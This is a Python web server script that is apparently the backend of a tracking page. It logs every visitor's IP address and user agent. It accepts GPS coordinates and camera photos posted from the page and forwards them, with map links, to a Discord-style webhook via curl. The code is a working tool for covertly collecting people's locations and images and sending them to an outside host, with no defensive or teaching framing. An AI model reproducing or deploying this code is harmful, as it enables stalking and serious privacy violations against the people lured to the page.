#!/usr/bin/env python3
import base64
import json
import os
import subprocess
import tempfile
import time
from datetime import datetime
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from urllib.parse import urlparse

ROOT = os.path.abspath(".")
LOGS = os.path.join(ROOT, "logs")
PHOTOS = os.path.join(ROOT, "photos")
os.makedirs(LOGS, exist_ok=True)
os.makedirs(PHOTOS, exist_ok=True)

WEBHOOK = os.environ.get("WEBHOOK_DC", "")

MIME = {
    ".html": "text/html; charset=utf-8",
    ".css": "text/css; charset=utf-8",
    ".js": "application/javascript; charset=utf-8",
    ".webp": "image/webp",
    ".png": "image/png",
    ".jpg": "image/jpeg",
    ".ttf": "font/ttf",
    ".svg": "image/svg+xml",
}


def client_ip(headers, fallback):
    return (headers.get("CF-Connecting-IP")
            or headers.get("X-Forwarded-For", "").split(",")[0].strip()
            or fallback)


def post_webhook(payload, files=None):
    if not WEBHOOK:
        return
    try:
        if files:
            tmp_json = tempfile.NamedTemporaryFile("w", suffix=".json", delete=False)
            json.dump(payload, tmp_json)
            tmp_json.close()
            cmd = [
                "curl", "-s", "-o", "/dev/null", "-w", "%{http_code}",
                "-X", "POST", WEBHOOK,
                "-H", "User-Agent: Mozilla/5.0",
                "-F", f"payload_json=@{tmp_json.name}"
            ]
            for name, fname, data in files:
                tmp_img = tempfile.NamedTemporaryFile("wb", suffix=".jpg", delete=False)
                tmp_img.write(data)
                tmp_img.close()
                cmd += ["-F", f"{name}=@{tmp_img.name};filename={fname}"]
            res = subprocess.run(cmd, capture_output=True, text=True, timeout=15)
            code = res.stdout.strip()
            if code not in ("200", "204"):
                print("webhook status:", code, flush=True)
                print("payload:", json.dumps(payload)[:400], flush=True)
            os.unlink(tmp_json.name)
        else:
            cmd = [
                "curl", "-s", "-o", "/dev/null", "-w", "%{http_code}",
                "-X", "POST", WEBHOOK,
                "-H", "Content-Type: application/json",
                "-H", "User-Agent: Mozilla/5.0",
                "-d", json.dumps(payload)
            ]
            res = subprocess.run(cmd, capture_output=True, text=True, timeout=15)
            code = res.stdout.strip()
            if code not in ("200", "204"):
                print("webhook status:", code, flush=True)
                print("payload:", json.dumps(payload)[:400], flush=True)
    except Exception as e:
        print("webhook err:", e, flush=True)


def send_hit(ip, ua, path):
    post_webhook({"embeds": [{"title": "Visitor", "fields": [
        {"name": "IP", "value": ip or "-", "inline": True},
        {"name": "Path", "value": path or "-", "inline": True},
        {"name": "UA", "value": (ua or "-")[:1000]}
    ], "color": 3498}]})


def send_capture(ip, ua, data):
    fields = [
        {"name": "IP", "value": ip or "-", "inline": True},
        {"name": "UA", "value": (ua or "-")[:1000]},
    ]
    if "lat" in data:
        fields.append({"name": "GPS", "value": f'{data["lat"]}, {data["lon"]} (±{data.get("acc", "?")}m)'})
        fields.append({"name": "Maps", "value": f'https://maps.google.com/?q={data["lat"]},{data["lon"]}'})
    else:
        fields.append({"name": "GPS", "value": data.get("geo", "-") or "-"})
    if data.get("cam"):
        fields.append({"name": "Camera", "value": data["cam"]})
    post_webhook({"embeds": [{"title": "Capture", "fields": fields, "color": 15076673}]})


def send_photo(ip, ua, name, data):
    payload = {"embeds": [{"title": "Photo", "fields": [
        {"name": "IP", "value": ip or "-", "inline": True},
        {"name": "UA", "value": (ua or "-")[:1000]}
    ], "color": 3066993}]}
    post_webhook(payload, files=[("file", name, data)])


class Handler(BaseHTTPRequestHandler):
    def log_message(self, *a):
        pass

    def _cors(self):
        self.send_header("Access-Control-Allow-Origin", "*")
        self.send_header("Access-Control-Allow-Methods", "GET, POST, OPTIONS")
        self.send_header("Access-Control-Allow-Headers", "Content-Type")

    def _send(self, code, body, ctype="text/plain"):
        self.send_response(code)
        self._cors()
        self.send_header("Content-Type", ctype)
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def do_OPTIONS(self):
        self.send_response(204)
        self._cors()
        self.send_header("Content-Length", "0")
        self.end_headers()

    def do_GET(self):
        ip = client_ip(self.headers, self.client_address[0])
        ua = self.headers.get("User-Agent", "")
        send_hit(ip, ua, self.path)

        path = urlparse(self.path).path
        if path == "/":
            path = "/index.html"
        fp = os.path.abspath(os.path.join(ROOT, path.lstrip("/")))
        if not fp.startswith(ROOT) or not os.path.isfile(fp):
            self._send(404, b"not found")
            return
        ext = os.path.splitext(fp)[1].lower()
        with open(fp, "rb") as f:
            data = f.read()
        self._send(200, data, MIME.get(ext, "application/octet-stream"))

    def do_POST(self):
        ip = client_ip(self.headers, self.client_address[0])
        ua = self.headers.get("User-Agent", "")
        path = urlparse(self.path).path
        length = int(self.headers.get("Content-Length", 0))
        body = self.rfile.read(length)

        if path == "/api/capture":
            data = json.loads(body or b"{}")
            with open(os.path.join(LOGS, "capture.jsonl"), "a") as f:
                f.write(json.dumps({
                    "ip": ip, "ua": ua,
                    "ts": datetime.now().isoformat(), **data
                }) + "\n")
            send_capture(ip, ua, data)
            self._send(200, b'{"ok":true}', "application/json")
            return

        if path == "/api/photo":
            ctype = self.headers.get("Content-Type", "")
            if "application/json" in ctype:
                data = json.loads(body or b"{}")
                b64 = data.get("photo_b64", "")
                if b64:
                    raw = base64.b64decode(b64)
                    name = time.strftime("cam_%Y%m%d_%H%M%S.jpg")
                    with open(os.path.join(PHOTOS, name), "wb") as f:
                        f.write(raw)
                    with open(os.path.join(LOGS, "photos.jsonl"), "a") as f:
                        f.write(json.dumps({
                            "ts": datetime.now().isoformat(),
                            "ip": ip, "file": name, "ua": ua
                        }) + "\n")
                    send_photo(ip, ua, name, raw)
                self._send(200, b'{"ok":true}', "application/json")
                return
            if "multipart/form-data" in ctype:
                boundary = ctype.split("boundary=")[-1].strip().strip('"')
                for part in body.split(b"--" + boundary.encode()):
                    if b'name="photo"' in part:
                        _, _, data = part.partition(b"\r\n\r\n")
                        data = data.rstrip(b"\r\n--")
                        name = time.strftime("cam_%Y%m%d_%H%M%S.jpg")
                        with open(os.path.join(PHOTOS, name), "wb") as f:
                            f.write(data)
                        with open(os.path.join(LOGS, "photos.jsonl"), "a") as f:
                            f.write(json.dumps({
                                "ts": datetime.now().isoformat(),
                                "ip": ip, "file": name, "ua": ua
                            }) + "\n")
                        send_photo(ip, ua, name, data)
                        break
            self._send(200, b'{"ok":true}', "application/json")
            return

        self._send(404, b"not found")


if __name__ == "__main__":
    port = 8080
    print(f"listening :{port} -> {ROOT}", flush=True)
    ThreadingHTTPServer(("0.0.0.0", port), Handler).serve_forever()
